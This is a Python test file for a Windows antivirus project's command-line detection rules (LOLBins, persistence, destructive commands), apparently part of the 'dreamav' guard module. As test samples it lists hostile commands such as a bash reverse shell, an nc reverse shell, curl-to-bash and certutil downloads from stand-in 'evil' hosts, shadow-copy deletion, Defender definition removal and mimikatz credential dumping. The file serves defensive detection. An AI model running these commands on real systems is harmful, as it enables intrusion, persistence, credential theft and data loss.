"""R3 命令行行为规则：高信号 LOLBin/持久化/破坏命令。"""
from __future__ import annotations

from dreamav.guard.rules import COMMAND_RULES, match_command_rule


def test_command_rules_cover_high_signal_lolbins() -> None:
    samples = {
        r"powershell.exe -NoP -enc SQBFAFgA": "cmd.powershell_encoded",
        r"powershell -c \"IEX (New-Object Net.WebClient).DownloadString('http://x')\"": "cmd.powershell_download",
        r"certutil.exe -urlcache -split -f http://x/a.exe C:\temp\a.exe": "cmd.certutil_urlcache",
        r"bitsadmin /transfer job http://x/a.exe C:\temp\a.exe": "cmd.bitsadmin_transfer",
        r"mshta.exe https://evil/x.hta": "cmd.mshta_remote",
        r"regsvr32.exe /s /u /i:https://evil/x.sct scrobj.dll": "cmd.regsvr32_remote",
        r"wmic.exe process call create \"cmd /c whoami\"": "cmd.wmic_process_create",
        r"vssadmin.exe delete shadows /all /quiet": "cmd.vssadmin_shadow_delete",
        r"wbadmin delete catalog -quiet": "cmd.wbadmin_delete",
        r"bcdedit.exe /set {default} recoveryenabled No": "cmd.bcdedit_modify",
        r"netsh advfirewall set allprofiles state off": "cmd.firewall_off",
        r"sc.exe create Demo binPath= C:\Users\Public\evil.exe": "cmd.sc_create_temp",
        r"msiexec.exe /i https://evil/a.msi /qn": "cmd.msiexec_remote",
        r"reg.exe add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v X /d evil.exe": "cmd.reg_run_add",
        r"net.exe user attacker P@ss /add": "cmd.net_user_add",
        r"curl.exe -o C:\temp\a.exe https://evil/a.exe": "cmd.curl_temp",
        r"schtasks.exe /create /tn X /tr evil.exe": "cmd.schtasks_create",
        r"certutil.exe -decode C:\Temp\a.b64 C:\Temp\a.exe": "cmd.certutil_decode",
        r"rundll32 C:\Users\Public\a.dll,Start": "cmd.rundll32_appdata",
        r"regsvr32 /s C:\Users\Public\a.dll": "cmd.regsvr32_appdata",
        r"mshta C:\Users\Public\a.hta": "cmd.mshta_appdata",
        r'forfiles /p C:\Windows /c "cmd /c calc"': "cmd.forfiles_exec",
        r"pcalua -a C:\temp\a.exe": "cmd.pcalua",
        r"installutil C:\Users\Public\a.dll": "cmd.installutil_appdata",
        r"MpCmdRun.exe -RemoveDefinitions -All": "cmd.mpcmdrun_remove_defs",
        r'powershell -c "Get-WmiObject Win32_ShadowCopy | ForEach-Object {$_.Delete()}"':
            "cmd.ps_shadowcopy_delete",
        r"schtasks /create /tn X /xml C:\Users\Public\t.xml":
            "cmd.schtasks_temp_xml",
        r"rundll32.exe url.dll,FileProtocolHandler http://evil/a.exe":
            "cmd.rundll32_url",
        r"regsvr32.exe /s C:\x\a.sct": "cmd.regsvr32_sct",
        r"cmstp.exe /s C:\temp\a.inf": "cmd.cmstp_inf",
        r"msbuild.exe C:\Users\Public\a.xml": "cmd.msbuild_inline",
        r"wsl.exe cmd.exe /c calc": "cmd.wsl_cmd",
        r"bash -i >& /dev/tcp/1.2.3.4/4444 0>&1": "cmd.bash_reverse",
        r"nc.exe -e cmd.exe 1.2.3.4 4444": "cmd.nc_reverse",
        r"ngrok.exe tcp 3389": "cmd.tunnel_tool",
        r"powershell.exe -File C:\Users\Public\a.ps1": "cmd.powershell_temp_file",
        r"cmd.exe /c C:\Users\Public\a.exe": "cmd.cmd_temp_exec",
        r"curl.exe http://evil/a.sh | bash": "cmd.curl_pipe_shell",
        r"reg add HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server /v fDenyTSConnections /d 0":
            "cmd.rdp_enable",
        r"net share data=C:\Users\Public": "cmd.share_create",
        r"net use \\host\C$": "cmd.admin_share",
        r"mimikatz.exe \"sekurlsa::logonpasswords\"": "cmd.ntlm_dump",
        r"sc.exe stop wuauserv": "cmd.wuauserv_disable",
        r"type secret > C:\temp\a.txt:hidden": "cmd.ads_hide",
        r"wmic process list /format:https://evil/a.xsl": "cmd.wmic_xsl",
        r"mshta vbscript:CreateObject(\"WScript.Shell\").Run(\"calc\")": "cmd.mshta_vbscript",
        r"wscript C:\Users\Public\a.vbs": "cmd.script_temp",
        r"powershell -c \"[Reflection.Assembly]::Load($bytes)\"": "cmd.powershell_reflection",
        r"netsh advfirewall firewall add rule name=X dir=in action=allow protocol=TCP localport=4444":
            "cmd.firewall_rule_add",
        r"echo 127.0.0.1 update.microsoft.com >> C:\Windows\System32\drivers\etc\hosts":
            "cmd.hosts_write",
        r"route add 10.0.0.0 mask 255.0.0.0 192.168.1.1 -p": "cmd.route_persist",
        r"netsh interface ipv4 set dns name=Wi-Fi static 8.8.8.8": "cmd.dns_change",
        r"netsh winhttp set proxy 127.0.0.1:8080": "cmd.proxy_set",
        r"schtasks /create /tn X /tr evil.exe /sc onlogon": "cmd.schtasks_logon",
        r"winrm quickconfig -quiet": "cmd.winrm_enable",
        r"sc.exe \\host create Updater binPath= C:\\Users\\Public\\x.exe":
            "cmd.remote_service_create",
    }
    for command, rule_id in samples.items():
        rule = match_command_rule(command)
        assert rule is not None, command
        assert rule.id == rule_id, (command, rule.id)


def test_benign_commands_do_not_match() -> None:
    for command in (
        r"C:\Windows\System32\notepad.exe",
        r"powershell.exe -NoProfile -Command Get-Process",
        r"certutil.exe -hashfile sample.exe SHA256",
        r"sc.exe query Demo",
        r"schtasks.exe /query /fo csv",
        r"net.exe user",
        r"bcdedit.exe /enum",
        r"msiexec.exe /i C:\Program Files\App\setup.msi /qn",
        r"pcalua -?",
        r"installutil C:\Program Files\App\a.dll",
        r"MpCmdRun.exe -SignatureUpdate",
        r'powershell -c "Get-WmiObject Win32_ShadowCopy"',
        r"schtasks /query /fo LIST",
        r"winrm enumerate winrm/config/listener",
    ):
        assert match_command_rule(command) is None, command


def test_command_rule_ids_are_unique() -> None:
    ids = [rule.id for rule in COMMAND_RULES]
    assert len(ids) == len(set(ids))
    assert len(ids) >= 12


def test_guard_emits_command_event(tmp_path) -> None:
    from dreamav.guard import Guard

    guard = Guard({"mode": "monitor"}, engine_factory=lambda: None)
    try:
        guard._on_process(
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            424242, "powershell.exe",
            r"powershell.exe -NoP -enc SQBFAFgA",
        )
        events = guard.events()
        assert any(event.get("rule") == "cmd.powershell_encoded"
                   and event.get("action") == "observed" for event in events)
    finally:
        guard.stop()


def test_powershell_rule_abbreviations_and_pwsh() -> None:
    for command in (
        r"powershell.exe -w hidden -NoP -e SQBFAFgA",
        r"powershell.exe -w hidden -ec SQBFAFgA",
        r"powershell.exe -w hidden -encoded SQBFAFgA",
        r"powershell.exe -w hidden -encodedc SQBFAFgA",
        r"pwsh.exe -WindowStyle Hidden -Command Get-Process",
        r"powershell.exe -windowsty Hidden -Command Get-Process",
        r"powershell.exe -w hi -Command Get-Process",
        r"ps.exe -w hidden -EncodedCommand SQBFAFgA",
    ):
        rule = match_command_rule(command)
        assert rule is not None, command
        assert rule.id in ("cmd.powershell_encoded", "cmd.ps_hidden"), (command, rule.id)
    assert match_command_rule(r"powershell.exe -WindowStyle Normal -Command Get-Process") is None


def test_start_process_quoted_encoded_argument_does_not_bypass() -> None:
    command = (
        r'''powershell.exe -Command "Start-Process powershell -WindowStyle Hidden '''
        r'''-ArgumentList '-EncodedCommand',SQBFAFgA"'''
    )
    rule = match_command_rule(command)
    assert rule is not None
    assert rule.id == "cmd.powershell_encoded"
